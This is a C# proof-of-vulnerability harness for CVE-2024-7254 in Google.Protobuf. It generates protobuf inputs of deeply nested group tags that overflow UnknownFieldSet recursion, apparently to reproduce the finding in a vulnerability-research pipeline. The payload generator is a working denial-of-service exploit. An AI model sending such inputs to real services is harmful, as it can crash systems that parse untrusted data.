// PoV — Google.Protobuf, nested groups (CVE-2024-7254 vector). Uses the shared NuGet harness
// (ttt/nuget/Ttt.PovRunner): generate g(n), consume, one line per level until the consumer dies or the
// watchdog fires.
//
//   dotnet run                      escalate g(1), g(2), ...
//   dotnet run -- --emit ../input   rewrite the committed payloads
//
// Built from the .NET TTT finding for this loader (results/ttt-analysis.txt): the self-referential
// UnknownFieldSet -> groupList -> UnknownField composite and its triggered traversal
// UnknownFieldSet.MergeFieldFrom -> ParsingPrimitivesMessages.ReadGroup -> UnknownFieldSet.MergeGroupFrom,
// reachable from a message's ParseFrom. Parsing an empty message over deeply nested group tags
// (start-group 0x0b / end-group 0x0c on field 1) recurses once per group level.
// (Same nested-groups payload family as the mvn/pypi/go Protobuf instances.)
using Ttt.PovRunner;
using Google.Protobuf.WellKnownTypes;

// `n` nested start-group tags (0x0b = field 1, wire type 3) then n end-group tags (0x0c = field 1,
// wire type 4). Scaled x200 per level so the depth climbs well past the default recursion limit (100).
static byte[] Generate(int level)
{
    var n = Math.Max(1, level) * 200;
    var b = new byte[2 * n];
    for (var i = 0; i < n; i++) b[i] = 0x0b;
    for (var i = n; i < 2 * n; i++) b[i] = 0x0c;
    return b;
}

static void Consume(byte[] data)
{
    // Empty collects the groups as unknown fields; UnknownFieldSet recurses once per nested group.
    Empty.Parser.ParseFrom(data);
}

return BoundedRunner.Run(args, Generate, Consume, "nested-groups-{0}.pb");
